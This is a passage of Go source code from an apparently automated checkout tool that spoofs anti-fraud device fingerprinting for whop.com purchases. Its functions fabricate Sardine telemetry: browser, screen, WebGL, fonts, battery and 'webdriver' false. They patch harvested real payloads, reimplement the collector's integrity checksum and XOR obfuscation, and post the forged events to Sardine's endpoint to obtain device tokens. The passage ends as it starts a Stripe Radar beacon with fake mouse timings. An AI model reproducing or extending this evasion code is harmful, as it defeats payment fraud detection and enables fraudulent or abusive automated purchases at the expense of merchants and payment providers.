			vendor := strField(p209, "vendorUnmasked")
			renderer := strField(p209, "rendererUnmasked")
			if vendor != "" && renderer != "" {
				id.WebGLVendor = vendor
				id.WebGLRenderer = renderer
			}
		}
	}
}

// sardineDNSToken is the k001 DNS-probe token (30 chars, base36 alphabet).
func sardineDNSToken() string {
	const alphabet = "0123456789abcdefghijklmnopqrstuvwxyz"
	var sb strings.Builder
	for i := 0; i < 30; i++ {
		sb.WriteByte(alphabet[mrand.IntN(len(alphabet))])
	}
	return sb.String()
}

// sardineSDDtChecksum reproduces the collector's `sdDt` integrity tag: first 16
// hex chars of SHA-512 over "<userAgent>,<time>,<timezone>,<payloadLen>", with
// hex letters a-f remapped to digits 0-5. len is computed BEFORE appending sdDt.
func sardineSDDtChecksum(client, payload [][]any) string {
	lookup := func(pairs [][]any, key string) string {
		for _, p := range pairs {
			if len(p) >= 2 && p[0] == key {
				return pyStr(p[1])
			}
		}
		return ""
	}
	ua := lookup(payload, "userAgent")
	tz := lookup(payload, "timezone")
	t := lookup(client, "time")
	n := len(payload)
	h := sha512Hex(fmt.Sprintf("%s,%s,%s,%d", ua, t, tz, n))[:16]
	var sb strings.Builder
	for _, ch := range h {
		if ch >= '0' && ch <= '9' {
			sb.WriteRune(ch)
		} else {
			sb.WriteString(strconv.Itoa(int(ch - 'a')))
		}
	}
	return sb.String()
}

// sardineGzipXOR gzips the UTF-8 JSON (gzip header mtime = now, default level)
// then XORs every byte with its index & 0xff.
func sardineGzipXOR(plaintext []byte) []byte {
	var buf bytes.Buffer
	mtime := uint32(time.Now().Unix())
	// Go's gzip.Writer writes mtime=0 in the header; patch it after writing.
	zw := gzip.NewWriter(&buf)
	_, _ = zw.Write(plaintext)
	_ = zw.Close()
	gz := buf.Bytes()
	if len(gz) >= 8 {
		gz[4] = byte(mtime)
		gz[5] = byte(mtime >> 8)
		gz[6] = byte(mtime >> 16)
		gz[7] = byte(mtime >> 24)
		// OS byte 0xff ("unknown") matches both Python 3.13's gzip.compress
		// and Go's compress/gzip, so no patch needed.
	}
	out := make([]byte, len(gz))
	for i, b := range gz {
		out[i] = b ^ byte(i&0xff)
	}
	return out
}

// sardineClientEnvelope is the synthetic `client` [k,v] list in live key order.
func sardineClientEnvelope(ssk, checkoutURL string, nowMs int64) [][]any {
	path := "/checkout/"
	if u, err := url.Parse(checkoutURL); err == nil && u.Path != "" {
		path = u.Path
	}
	if !strings.HasSuffix(path, "/") {
		path += "/"
	}
	return [][]any{
		{"clientId", sardineClientID},
		{"partnerId", ""},
		{"sessionKey", ssk},
		{"parentSessionKey", ""},
		{"bm", "on"},
		{"enableGeoLocation", "off"},
		{"enablePortScanning", "off"},
		{"enableDNS", "on"},
		{"enableRecorder", "off"},
		{"collector", sardineCollectorDomain},
		{"pixel", sardinePixelURL},
		{"location", checkoutURL},
		{"revision", sardineRevision},
		{"flow", path},
		{"referrer", ""},
		{"dnsBaseDomain", sardineDNSDomain},
		{"time", strconv.FormatInt(nowMs, 10)},
	}
}

// patchSardineTemplateClient patches the dynamic fields of a harvested client.
func patchSardineTemplateClient(tplClient [][]any, ssk, checkoutURL string, nowMs int64) [][]any {
	path := "/checkout/"
	if u, err := url.Parse(checkoutURL); err == nil && u.Path != "" {
		path = u.Path
	}
	if !strings.HasSuffix(path, "/") {
		path += "/"
	}
	out := make([][]any, 0, len(tplClient))
	for _, p := range tplClient {
		k, v := p[0], p[1]
		switch k {
		case "sessionKey":
			if ssk != "" {
				v = ssk
			}
		case "location":
			v = checkoutURL
		case "flow":
			if strings.Contains(pyStr(v), "/") {
				v = path
			}
		case "referrer":
			if v == nil {
				v = ""
			}
		case "time":
			v = strconv.FormatInt(nowMs, 10)
		}
		out = append(out, []any{k, v})
	}
	return out
}

func jv(v any) string { return jcompact(v) }

// patchJSONObject merges updates into a JSON-object string, compact on output.
func patchJSONObject(value string, updates map[string]any) string {
	var obj map[string]any
	if err := json.Unmarshal([]byte(value), &obj); err != nil || obj == nil {
		return value
	}
	for k, v := range updates {
		obj[k] = v
	}
	return jcompact(obj)
}

// patchSardineTemplatePayload patches the identity-bound fields of a harvested
// payload (desktop) onto this run.
func patchSardineTemplatePayload(id *identity, tzName string, tzOffsetMin int, language string, nowMs int64, tplPayload [][]any) [][]any {
	ua := id.UserAgent
	sw, sh := id.ScreenWidth, id.ScreenHeight
	aw, ah := id.ScreenAvailWidth, id.ScreenAvailHeight
	dpr := id.DevicePixelRatio
	cd := id.ColorDepth
	hc := id.HardwareConcurrency
	dm := id.DeviceMemoryGB
	maxTouch := id.MaxTouchPoints
	wv, wr := id.WebGLVendor, id.WebGLRenderer
	languages := []string{language, strings.SplitN(language, "-", 2)[0]}
	tzOff := -tzOffsetMin
	mobile := id.IsMobile

	src := map[string]string{}
	for _, p := range tplPayload {
		src[p[0].(string)] = p[1].(string)
	}
	order := "wh"
	if sdRaw, ok := src["screenDetails"]; ok {
		var sd map[string]any
		_ = json.Unmarshal([]byte(sdRaw), &sd)
		res := src["screenResolution"]
		parts := strings.SplitN(res, "x", 2)
		if len(parts) == 2 {
			a, _ := strconv.Atoi(parts[0])
			b, _ := strconv.Atoi(parts[1])
			w, _ := asNumber(sd["width"])
			h, _ := asNumber(sd["height"])
			if float64(a) != w || float64(b) != h {
				order = "hw"
			}
		}
	}
	resStr := func(w, h int) string {
		if order == "wh" {
			return fmt.Sprintf("%dx%d", w, h)
		}
		return fmt.Sprintf("%dx%d", h, w)
	}
	orientation := "landscape-primary"
	if sh > sw {
		orientation = "portrait-primary"
	}
	screenObj := map[string]any{
		"width": sw, "height": sh, "availWidth": aw, "availHeight": ah,
		"colorDepth": cd, "pixelDepth": cd,
		"orientation": map[string]any{"angle": 0, "type": orientation, "onchange": map[string]any{}},
	}
	patchScreen := func(v string) string {
		var obj map[string]any
		if err := json.Unmarshal([]byte(v), &obj); err != nil || obj == nil {
			return v
		}
		if o, ok := obj["o"].(map[string]any); ok {
			for k, sv := range screenObj {
				o[k] = sv
			}
			if !truthy(o["modified"]) {
				o["modified"] = []any{}
			}
		} else {
			for k, sv := range screenObj {
				obj[k] = sv
			}
		}
		return jcompact(obj)
	}
	tsOffsets := []struct {
		k   string
		off int64
	}{
		{"loaderInit", -3500}, {"collectorInit", -2500}, {"collectMetadataAndSend", -800},
		{"async get callback", -400}, {"compute checksum and obfuscate payload", -100},
	}
	out := make([][]any, 0, len(tplPayload))
	for _, p := range tplPayload {
		k, v := p[0].(string), p[1].(string)
		switch k {
		case "sdDt":
			continue // recomputed by the caller
		case "k001":
			v = id.SardineDNSToken
		case "sdkVersion":
			v = sardineSDKVersion
		case "userAgent":
			v = ua
		case "language":
			v = language
		case "colorDepth":
			v = strconv.Itoa(cd)
		case "deviceMemory":
			v = strconv.Itoa(dm)
		case "hardwareConcurrency":
			v = strconv.Itoa(hc)
		case "screenResolution":
			v = resStr(sw, sh)
		case "availableScreenResolution":
			v = resStr(aw, ah)
		case "timezoneOffset":
			v = strconv.Itoa(tzOff)
		case "timezone":
			v = tzName
		case "platform":
			v = id.Platform
		case "touchSupport":
			if mobile {
				v = fmt.Sprintf("%d,true,true", maxTouch)
			} else {
				v = fmt.Sprintf("%d,false,false", maxTouch)
			}
		case "webglVendorAndRenderer":
			v = wv + "~" + wr
		case "navigator":
			v = patchJSONObject(v, map[string]any{
				"userAgent": ua, "languages": languages, "language": language,
				"platform": id.Platform, "hardwareConcurrency": hc, "deviceMemory": dm,
				"maxTouchPoints": maxTouch,
			})
		case "windowDetails":
			v = patchJSONObject(v, map[string]any{"outerWidth": sw, "outerHeight": sh, "devicePixelRatio": dpr})
		case "screenDetails", "p211":
			v = patchScreen(v)
		case "p204":
			v = patchJSONObject(v, map[string]any{"o": ua})
		case "p209":
			v = patchJSONObject(v, map[string]any{"vendorUnmasked": wv, "rendererUnmasked": wr})
		case "batteryLevel":
			v = pyFloatF(float64(randInt(25, 99))/100, 2)
		case "isCharging":
			if mrand.Float64() < 0.85 {
				v = "false"
			} else {
				v = "true"
			}
		case "timestamps":
			var obj map[string]any
			_ = json.Unmarshal([]byte(v), &obj)
			anchor, hasAnchor := asNumber(obj["collectMetadataAndSend"])
			ts := map[string]any{}
			for _, e := range tsOffsets {
				if ov, ok := asNumber(obj[e.k]); hasAnchor && ok && anchor == math.Trunc(anchor) && ov == math.Trunc(ov) {
					ts[e.k] = nowMs - 800 + (int64(ov) - int64(anchor))
				} else {
					ts[e.k] = nowMs + e.off
				}
			}
			v = jcompact(ts)
		}
		out = append(out, []any{k, v})
	}
	return out
}

// sardineBuildPayload is the synthetic device-intelligence payload: the same
// tag set and ordering as the reference collector schema, with compact values
// derived from the identity. (Simplification — see file header.)
func sardineBuildPayload(id *identity, tzName string, tzOffsetMin int, language string, nowMs int64) [][]any {
	ua := id.UserAgent
	sw, sh := id.ScreenWidth, id.ScreenHeight
	aw, ah := id.ScreenAvailWidth, id.ScreenAvailHeight
	dpr := id.DevicePixelRatio
	cd := id.ColorDepth
	hc := id.HardwareConcurrency
	dm := id.DeviceMemoryGB
	wv, wr := id.WebGLVendor, id.WebGLRenderer
	languages := []string{language, strings.SplitN(language, "-", 2)[0]}
	tzOff := -tzOffsetMin // JS getTimezoneOffset() = minutes WEST of UTC
	platSardine := "Win32"
	uadPlatform := windowsPlatform
	uadPlatformVersion, uaArch, uaBitness, mediaDevices := "19.0.0", "x86", "64", "a1v1o1"
	if id.SecChUAPlatformVersion != "" {
		uadPlatformVersion = id.SecChUAPlatformVersion
	}
	if id.IsMobile {
		platSardine = "Linux armv8l"
		uadPlatform = androidPlatform
		uadPlatformVersion, uaArch, uaBitness, mediaDevices = "10.0.0", "arm", "64", "a2v2o2"
		if id.SecChUAPlatformVersion != "" {
			uadPlatformVersion = id.SecChUAPlatformVersion
		}
	}
	major := chromeMajorFor(id)
	fullVer := chromeFullFor(id)
	_ = mediaDevices // the synthetic mediaDevices count below is fixed ("a1v1o1"/"a2v2o2")
	charging := "true"
	if mrand.Float64() < 0.85 {
		charging = "false"
	}

	navigator := map[string]any{
		"language": language, "languages": languages, "userAgent": ua, "platform": id.Platform,
		"hardwareConcurrency": hc, "deviceMemory": dm, "maxTouchPoints": id.MaxTouchPoints,
		"vendor": "Google Inc.", "webdriver": false, "pdfViewerEnabled": true,
		"doNotTrack": nil, "cookieEnabled": true, "onLine": true,
		"product": "Gecko", "productSub": "20030107", "vendorSub": "",
		"appCodeName": "Mozilla", "appName": "Netscape",
		"appVersion": strings.Replace(ua, "Mozilla/", "", 1),
		"buildID":    "20181001000000",
		"userAgentData": map[string]any{
			"brands": []map[string]string{
				{"brand": "Not-A.Brand", "version": "99"},
				{"brand": "Google Chrome", "version": major},
				{"brand": "Chromium", "version": major},
			},
			"mobile": id.IsMobile, "platform": uadPlatform, "platformVersion": uadPlatformVersion,
			"architecture": uaArch, "bitness": uaBitness, "model": "", "uaFullVersion": fullVer,
		},
	}
	if id.IsMobile {
		navigator["userAgentData"].(map[string]any)["model"] = "Pixel 7"
	}
	windowDetails := map[string]any{
		"innerHeight": id.InnerHeight, "innerWidth": id.InnerWidth,
		"outerWidth": sw, "outerHeight": sh, "devicePixelRatio": dpr, "length": 0,
		"modified": []string{"availHeight", "availWidth", "colorDepth", "height", "isExtended", "onchange", "orientation", "pixelDepth", "width"},
		"external": "function toString() { [native code] }", "hasFocus": true,
	}
	orientType := "landscape-primary"
	if sw < sh {
		orientType = "portrait-primary"
	}
	screenDetails := map[string]any{
		"availWidth": aw, "availHeight": ah, "width": sw, "height": sh,
		"colorDepth": cd, "pixelDepth": cd, "availLeft": 0, "availTop": 0,
		"orientation": map[string]any{"angle": 0, "type": orientType, "onchange": map[string]any{}},
		"onchange":    map[string]any{}, "isExtended": false, "modified": []any{},
	}
	browserDetails := map[string]any{"kind": "Chrome", "engine": "blink", "version": major, "mobile": id.IsMobile}
	docNames := " adoptedStyleSheets|URL|activeElement|adoptedStyleSheets|alinkColor|all|anchors|applets|baseURI|bgColor|body|characterSet|charset|childElementCount|childNodes|children|compatMode|contentType|cookie|currentScript|defaultView|designMode|dir|doctype|documentElement|documentURI|domain|embeds|featurePolicy|fgColor|firstElementChild|fonts|forms|fragmentDirective|fullscreen|fullscreenElement|fullscreenEnabled|head|hidden|images|implementation|inputEncoding|isConnected|lastElementChild|lastModified|linkColor|links|location|pictureInPictureElement|pictureInPictureEnabled|plugins|pointerLockElement|preferredStylesheetSet|readyState|referrer|rootElement|scripts|scrollingElement|selectedStylesheetSet|styleSheets|stylesheets|timeline|title|visibilityState|vlinkColor|xmlEncoding|xmlStandalone|xmlVersion"
	docList := strings.Split(docNames, "|")
	docStripped := make([]string, 0, len(docList))
	for _, n := range docList {
		docStripped = append(docStripped, strings.TrimSpace(n))
	}
	sort.Strings(docStripped)
	mediaDev := []map[string]string{
		{"deviceId": "default", "kind": "audioinput", "label": "", "groupId": tokenHex(16)},
		{"deviceId": "default", "kind": "videoinput", "label": "", "groupId": tokenHex(16)},
		{"deviceId": "default", "kind": "audiooutput", "label": "", "groupId": tokenHex(16)},
	}
	webglExts := []string{
		"ANGLE_instanced_arrays", "EXT_blend_minmax", "EXT_clip_control", "EXT_color_buffer_half_float",
		"EXT_depth_clamp", "EXT_disjoint_timer_query", "EXT_float_blend", "EXT_frag_depth",
		"EXT_polygon_offset_clamp", "EXT_shader_texture_lod", "EXT_texture_compression_bptc",
		"EXT_texture_compression_rgtc", "EXT_texture_filter_anisotropic", "EXT_texture_mirror_clamp_to_edge",
		"EXT_sRGB", "KHR_parallel_shader_compile", "OES_element_index_uint", "OES_fbo_render_mipmap",
		"OES_standard_derivatives", "OES_texture_float", "OES_texture_float_linear", "OES_texture_half_float",
		"OES_texture_half_float_linear", "OES_vertex_array_object", "WEBGL_blend_func_extended",
		"WEBGL_color_buffer_float", "WEBGL_compressed_texture_s3tc", "WEBGL_compressed_texture_s3tc_srgb",
		"WEBGL_debug_renderer_info", "WEBGL_debug_shaders", "WEBGL_depth_texture", "WEBGL_draw_buffers",
		"WEBGL_lose_context", "WEBGL_multi_draw", "WEBGL_polygon_mode",
	}
	webglHashes := map[string]any{
		"ca": sha256Hex(`{"alpha":true,"antialias":true,"depth":true,"desynchronized":false,"failIfMajorPerformanceCaveat":false,"powerPreference":"default","premultipliedAlpha":true,"preserveDrawingBuffer":false,"stencil":false,"xrCompatible":false}`),
		"pm": sha256Hex(fmt.Sprintf(`{"ALIASED_LINE_WIDTH_RANGE":[1,1],"ALIASED_POINT_SIZE_RANGE":[1,1024],"ALPHA_BITS":8,"BLUE_BITS":8,"DEPTH_BITS":24,"FRAGMENT_UNIFORM_VECTORS":1024,"GREEN_BITS":8,"MAX_COMBINED_TEXTURE_IMAGE_UNITS":32,"MAX_FRAGMENT_UNIFORM_VECTORS":1024,"MAX_RENDERBUFFER_SIZE":16384,"MAX_TEXTURE_IMAGE_UNITS":16,"MAX_TEXTURE_SIZE":16384,"MAX_VARYING_VECTORS":30,"MAX_VERTEX_ATTRIBS":16,"MAX_VERTEX_TEXTURE_IMAGE_UNITS":16,"MAX_VERTEX_UNIFORM_VECTORS":4096,"RED_BITS":8,"STENCIL_BITS":0,"UNMASKED_RENDERER_WEBGL":%q,"UNMASKED_VENDOR_WEBGL":%q}`, wr, wv)),
		"sp": sha256Hex(`{"FRAGMENT_HIGH_FLOAT":[127,127,23],"VERTEX_HIGH_FLOAT":[127,127,23]}`),
		"xe": sha256Hex(jcompact(webglExts)),
		"xp": sha256Hex(`{}`),
		"xu": []any{},
	}
	// fpjs labels for the static fallback set (reference _WEBGL_PARAM_LABELS).
	labels := map[string]string{
		"ALIASED_LINE_WIDTH_RANGE": "aliased line width range", "ALIASED_POINT_SIZE_RANGE": "aliased point size range",
		"ALPHA_BITS": "alpha bits", "BLUE_BITS": "blue bits", "DEPTH_BITS": "depth bits", "GREEN_BITS": "green bits",
		"MAX_COMBINED_TEXTURE_IMAGE_UNITS": "max combined texture image units", "MAX_CUBE_MAP_TEXTURE_SIZE": "max cube map texture size",
		"MAX_FRAGMENT_UNIFORM_VECTORS": "max fragment uniform vectors", "MAX_RENDERBUFFER_SIZE": "max render buffer size",
		"MAX_TEXTURE_IMAGE_UNITS": "max texture image units", "MAX_TEXTURE_SIZE": "max texture size",
		"MAX_VARYING_VECTORS": "max varying vectors", "MAX_VERTEX_ATTRIBS": "max vertex attribs",
		"MAX_VERTEX_TEXTURE_IMAGE_UNITS": "max vertex texture image units", "MAX_VERTEX_UNIFORM_VECTORS": "max vertex uniform vectors",
		"MAX_VIEWPORT_DIMS": "max viewport dims", "RED_BITS": "red bits", "STENCIL_BITS": "stencil bits", "SUBPIXEL_BITS": "subpixel bits",
	}
	webglEntries := []string{"extensions:" + strings.Join(webglExts, ";")}
	for _, enum := range []string{
		"ALIASED_LINE_WIDTH_RANGE", "ALIASED_POINT_SIZE_RANGE", "ALPHA_BITS", "BLUE_BITS", "DEPTH_BITS", "GREEN_BITS",
		"MAX_COMBINED_TEXTURE_IMAGE_UNITS", "MAX_CUBE_MAP_TEXTURE_SIZE", "MAX_FRAGMENT_UNIFORM_VECTORS",
		"MAX_RENDERBUFFER_SIZE", "MAX_TEXTURE_IMAGE_UNITS", "MAX_TEXTURE_SIZE", "MAX_VARYING_VECTORS",
		"MAX_VERTEX_ATTRIBS", "MAX_VERTEX_TEXTURE_IMAGE_UNITS", "MAX_VERTEX_UNIFORM_VECTORS", "MAX_VIEWPORT_DIMS",
		"RED_BITS", "STENCIL_BITS", "SUBPIXEL_BITS",
	} {
		val := map[string]string{
			"ALIASED_LINE_WIDTH_RANGE": "[1, 1]", "ALIASED_POINT_SIZE_RANGE": "[1, 1024]", "ALPHA_BITS": "8",
			"BLUE_BITS": "8", "DEPTH_BITS": "24", "GREEN_BITS": "8", "MAX_COMBINED_TEXTURE_IMAGE_UNITS": "32",
			"MAX_CUBE_MAP_TEXTURE_SIZE": "16384", "MAX_FRAGMENT_UNIFORM_VECTORS": "1024", "MAX_RENDERBUFFER_SIZE": "16384",
			"MAX_TEXTURE_IMAGE_UNITS": "16", "MAX_TEXTURE_SIZE": "16384", "MAX_VARYING_VECTORS": "30",
			"MAX_VERTEX_ATTRIBS": "16", "MAX_VERTEX_TEXTURE_IMAGE_UNITS": "16", "MAX_VERTEX_UNIFORM_VECTORS": "4096",
			"MAX_VIEWPORT_DIMS": "[32767, 32767]", "RED_BITS": "8", "STENCIL_BITS": "0", "SUBPIXEL_BITS": "4",
		}[enum]
		webglEntries = append(webglEntries, "webgl "+labels[enum]+":"+val)
	}
	webglEntries = append(webglEntries,
		"webgl renderer:WebKit WebGL",
		"webgl shading language version:WebGL GLSL ES 1.0 (OpenGL ES GLSL ES 1.0 Chromium)",
		"webgl vendor:WebKit",
		"webgl version:WebGL 1.0 (OpenGL ES 2.0 Chromium)",
		"webgl unmasked vendor:"+wv,
		"webgl unmasked renderer:"+wr,
	)
	for _, kind := range []string{"vertex", "fragment"} {
		for _, dtype := range []string{"float", "int"} {
			for _, grade := range []string{"high", "medium", "low"} {
				trio := [3]int{23, 127, 127}
				if dtype == "int" {
					trio = [3]int{0, 31, 30}
				}
				for _, suffix := range []struct {
					name string
					val  int
				}{{"precision", trio[0]}, {"precision rangeMin", trio[1]}, {"precision rangeMax", trio[2]}} {
					webglEntries = append(webglEntries, fmt.Sprintf("webgl %s shader %s %s %s:%d", kind, grade, dtype, suffix.name, suffix.val))
				}
			}
		}
	}
	// p206: sample of 5 fonts from the reported font list, sorted.
	fontList := []string(nil)
	if len(id.Fonts) > 0 {
		fontList = append(fontList, id.Fonts...)
	} else if id.IsMobile {
		fontList = []string{"Arial", "Courier New", "Georgia", "Roboto", "Times New Roman"}
	} else {
		fontList = []string{"Arial", "Arial Black", "Arial Narrow", "Calibri", "Cambria", "Candara", "Comic Sans MS", "Consolas", "Courier", "Courier New", "Georgia", "Impact", "Segoe UI", "Tahoma", "Times New Roman", "Trebuchet MS", "Verdana"}
	}
	idx := mrand.Perm(len(fontList))
	nSample := 5
	if len(fontList) < nSample {
		nSample = len(fontList)
	}
	sample := make([]string, 0, nSample)
	for _, i := range idx[:nSample] {
		sample = append(sample, fontList[i])
	}
	sort.Strings(sample)

	canvasSeed := strings.Join([]string{
		wv, wr, strconv.Itoa(sw), strconv.Itoa(sh), strconv.Itoa(cd),
		pyFloatG(dpr), ua,
	}, "|")
	canvasDataURL := "data:image/png;base64," + sha256Hex(canvasSeed) + sha256Hex(canvasSeed + "|canvas")[:32]
	audio := "124.04347527516074"
	if a, ok := asString(asMap(id.DeviceProfile)["audio"]); ok && a != "" {
		audio = a
	}
	k001 := id.SardineDNSToken
	if k001 == "" {
		k001 = sardineDNSToken()
	}

	payload := [][]any{
		{"k001", k001},
		{"sdkVersion", sardineSDKVersion},
		{"userAgent", ua},
		{"webdriver", "false"},
		{"language", language},
		{"colorDepth", strconv.Itoa(cd)},
		{"deviceMemory", strconv.Itoa(dm)},
		{"hardwareConcurrency", strconv.Itoa(hc)},
		{"screenResolution", fmt.Sprintf("%dx%d", sw, sh)},
		{"timezoneOffset", strconv.Itoa(tzOff)},
		{"timezone", tzName},
		{"sessionStorage", "true"},
		{"localStorage", "true"},
		{"indexedDb", "true"},
		{"addBehavior", "false"},
		{"openDatabase", "false"},
		{"cpuClass", "not available"},
		{"platform", platSardine},
		{"webglVendorAndRenderer", wv + "~" + wr},
		{"hasLiedLanguages", "false"},
		{"hasLiedResolution", "false"},
		{"hasLiedOs", "false"},
		{"hasLiedBrowser", "false"},
		{"touchSupport", fmt.Sprintf("%d,%v,%v", id.MaxTouchPoints, id.MaxTouchPoints != 0, id.MaxTouchPoints != 0)},
	}
	for _, f := range fontList {
		payload = append(payload, []any{"font", f})
	}
	payload = append(payload,
		[]any{"audio", audio},
		[]any{"webglImageHash", ""},
	)
	for _, e := range webglEntries {
		payload = append(payload, []any{"webgl", e})
	}
	payload = append(payload,
		[]any{"webrtcDetails", "webrtc collection timed out"},
		[]any{"hasNavigatorGeolocation", "true"},
		[]any{"pluginsTypeCheck", "true"},
		[]any{"hasWindowChrome", "false"},
		[]any{"hasWindowPhantom", "false"},
		[]any{"browserExtensions", "[]"},
		[]any{"isBrave", "false"},
		[]any{"isCryptoLibraryAvailable", "true"},
		[]any{"pluginsLength", "0"},
		[]any{"canvasHash", sha256Hex(canvasDataURL)},
		[]any{"prefersReducedMotion", "false"},
		[]any{"batteryLevel", pyFloatF(float64(randInt(25, 99))/100, 2)},
		[]any{"isCharging", charging},
		[]any{"hasBatteryAPI", "true"},
		[]any{"ColorGamut", "srgb"},
		[]any{"ContrastPreference", "no-preference"},
		[]any{"isCookiesEnabled", "false"},
		[]any{"isColorForced", "false"},
		[]any{"isHDR", "false"},
		[]any{"isColorInverted", ""},
		[]any{"MathFp", sardineMathFP},
		[]any{"MonochromeDepth", "0"},
		[]any{"OsCpu", ""},
		[]any{"VendorFlavors", ""},
		[]any{"Vendor", "Google Inc."},
		[]any{"navigator", jv(navigator)},
		[]any{"globalVariables", "[]"},
		[]any{"windowDetails", jv(windowDetails)},
		[]any{"documentDetails", jv(docStripped)},
		[]any{"screenDetails", jv(screenDetails)},
		[]any{"botDetails", "[]"},
		[]any{"browserDetails", jv(browserDetails)},
		[]any{"notificationPermissions", `[{"type":"NotificationPermission","state":"default"},{"type":"permissionState","state":"prompt"}]`},
		[]any{"process", `{"message":"window.process is undefined"}`},
		[]any{"mimeTypes", "true"},
		[]any{"mediaDevices", jv(mediaDev)},
		[]any{"p200", `{"r":-1,"o":null}`},
		[]any{"p201", `{"r":0,"o":{"supported":true,"smooth":true,"powerEfficient":true}}`},
		[]any{"p202", `{"r":0,"o":true}`},
		[]any{"p203", `{"r":0,"o":[]}`},
		[]any{"p204", jv(map[string]any{"r": 0, "o": ua})},
		[]any{"p206", jv(map[string]any{"r": 0, "o": jv(sample), "t": 5})},
		[]any{"p208", `{"r":0,"o":"file:"}`},
		[]any{"p209", jv(map[string]any{
			"version": "WebGL 1.0 (OpenGL ES 2.0 Chromium)", "vendor": "WebKit",
			"vendorUnmasked": wv, "renderer": "WebKit WebGL", "rendererUnmasked": wr,
			"shadingLanguageVersion": "WebGL GLSL ES 1.0 (OpenGL ES GLSL ES 1.0 Chromium)",
		})},
		[]any{"p210", jv(webglHashes)},
		[]any{"p211", jv(map[string]any{"r": 0, "o": func() map[string]any {
			m := map[string]any{}
			for k, v := range screenDetails {
				m[k] = v
			}
			m["modified"] = []string{"availWidth", "availHeight", "width", "height", "colorDepth", "pixelDepth", "availLeft", "availTop", "orientation", "constructor", "onchange", "isExtended", "addEventListener", "dispatchEvent", "removeEventListener", "when"}
			m["rfpActive"] = false
			return m
		}()})},
		[]any{"p212", jv(map[string]any{"r": 0, "o": jv([]map[string]any{{"signal": "idbdur", "fired": true, "detail": pyFloatF(randFloat(0.4, 1.8), 16)}}), "t": randInt(150, 600)})},
		[]any{"p213", `{"r":0,"o":255,"t":0}`},
		[]any{"p214", `{"r":0,"o":"rgb(0, 120, 212)","t":1}`},
		[]any{"p223", `{"r":0,"o":"{\"caption\":\"Arial\",\"icon\":\"Arial\",\"menu\":\"\\\"Segoe UI\\\"\",\"message-box\":\"Arial\",\"small-caption\":\"\\\"Segoe UI\\\"\",\"status-bar\":\"\\\"Segoe UI\\\"\"}","t":0}`},
		[]any{"timestamps", jv(map[string]any{
			"loaderInit": nowMs - 3500, "collectorInit": nowMs - 2500,
			"collectMetadataAndSend": nowMs - 800, "async get callback": nowMs - 400,
			"compute checksum and obfuscate payload": nowMs - 100,
		})},
	)
	return payload
}

func asString(v any) (string, bool) {
	s, ok := v.(string)
	return s, ok
}

func (r *whopRun) fireSardineBeacon(ctx context.Context, c *whopClient, ssk, checkoutURL string) {
	if ssk == "" {
		return
	}
	flow := "/checkout/"
	if u, err := url.Parse(checkoutURL); err == nil && u.Path != "" {
		flow = u.Path
	}
	u := orderedQuery(sardinePixelURL,
		"clientId", sardineClientID, "sessionKey", ssk, "flow", flow, "location", checkoutURL,
		"collectorDomain", sardineCollectorDomain, "revision", sardineRevision,
		"dnsBaseDomain", sardineDNSDomain, "bm", "on", "enableDNS", "on")
	resp, err := c.get(ctx, u, map[string]string{
		"accept":         "image/avif,image/webp,image/apng,image/svg+xml,image/*,*/*;q=0.8",
		"sec-fetch-dest": "image", "sec-fetch-mode": "no-cors", "sec-fetch-site": "cross-site",
	}, 10*time.Second)
	if err != nil {
		r.logf("Sardine pixel failed: %s", trunc(err.Error(), 80))
		return
	}
	r.lineOK("Sardine pixel", strconv.Itoa(resp.status))
}

// postSardineEvents POSTs the gzip+XOR /v1/events envelope. Returns the new
// deviceToken if the server mints one, else the one passed in.
func (r *whopRun) postSardineEvents(ctx context.Context, c *whopClient, ssk, checkoutURL string, id *identity, tzName string, tzOffsetMin int, language, deviceToken string) string {
	if ssk == "" {
		return deviceToken
	}
	nowMs := time.Now().UnixMilli()
	var client [][]any
	var payload [][]any
	var template map[string]any
	if !id.IsMobile {
		template = loadSardineTemplate(false)
	}
	if template != nil {
		tplClient := template["client"].([][]any)
		tplPayload := template["payload"].([][]any)
		client = patchSardineTemplateClient(tplClient, ssk, checkoutURL, nowMs)
		payload = patchSardineTemplatePayload(id, tzName, tzOffsetMin, language, nowMs, tplPayload)
		r.logf("Sardine payload: harvested template (%d entries)", len(payload))
	} else {
		client = sardineClientEnvelope(ssk, checkoutURL, nowMs)
		payload = sardineBuildPayload(id, tzName, tzOffsetMin, language, nowMs)
	}
	if sdDt := sardineSDDtChecksum(client, payload); sdDt != "" {
		payload = append(payload, []any{"sdDt", sdDt})
	}
	// Envelope built by hand to guarantee key order deviceToken, client, payload.
	envJSON := `{"deviceToken":` + jcompact(deviceToken) + `,"client":` + jcompact(client) + `,"payload":` + jcompact(payload) + `}`
	body := sardineGzipXOR([]byte(envJSON))
	resp, err := c.postRaw(ctx, "https://"+sardineCollectorDomain+"/v1/events", map[string]string{
		"accept":         "*/*",
		"sec-fetch-dest": "empty", "sec-fetch-mode": "cors", "sec-fetch-site": "cross-site",
		"origin": "https://whop.com",
	}, body, 15*time.Second)
	if err != nil {
		r.logf("Sardine /v1/events failed: %s", trunc(err.Error(), 80))
		return deviceToken
	}
	if resp.status == 200 {
		data, ok := resp.jsonMap()
		if !ok {
			data = map[string]any{}
		}
		if tok := strField(data, "deviceToken"); tok != "" {
			c.jar.set("_immortal|deviceToken", tok, ".sardine.ai", "/")
			r.lineOK("Sardine events", "deviceId="+trunc(strField(data, "deviceId"), 8)+"…")
			return tok
		}
		r.logf("Sardine /v1/events → 200 (no new token)")
		return deviceToken
	}
	r.logf("Sardine /v1/events → %d", resp.status)
	return deviceToken
}

// radarBitstring is a deterministic per-identity canvas/WebGL feature bitstring.
func radarBitstring(id *identity) string {
	seed := strings.Join([]string{
		id.WebGLVendor, id.WebGLRenderer, strconv.Itoa(id.ScreenWidth), strconv.Itoa(id.ScreenHeight),
		strconv.Itoa(id.ColorDepth), pyFloatG(id.DevicePixelRatio), strconv.Itoa(id.HardwareConcurrency),
		strconv.Itoa(id.DeviceMemoryGB),
	}, "|")
	h := sha256Bytes([]byte(seed))
	h1 := hex.EncodeToString(h[:])
	h2 := sha256Hex(h1)
	return h1 + h2
}

func mouseTimings() []int {
	out := make([]int, 0, 10)
	for i := 0; i < 10; i++ {
		if mrand.Float64() < 0.85 {
			out = append(out, randInt(8, 25))
		} else {
			out = append(out, randInt(30, 60))
		}
	}
	return out
}

// fireStripeRadarBeacon POSTs the m.stripe.com/6 fingerprint beacon (base64
// JSON), persists returned muid/sid cookies, then sends the mouse-timings track.
func (r *whopRun) fireStripeRadarBeacon(ctx context.Context, c *whopClient, id *identity, checkoutURL, language string, tzOffsetMin int, browserTZWest string) {
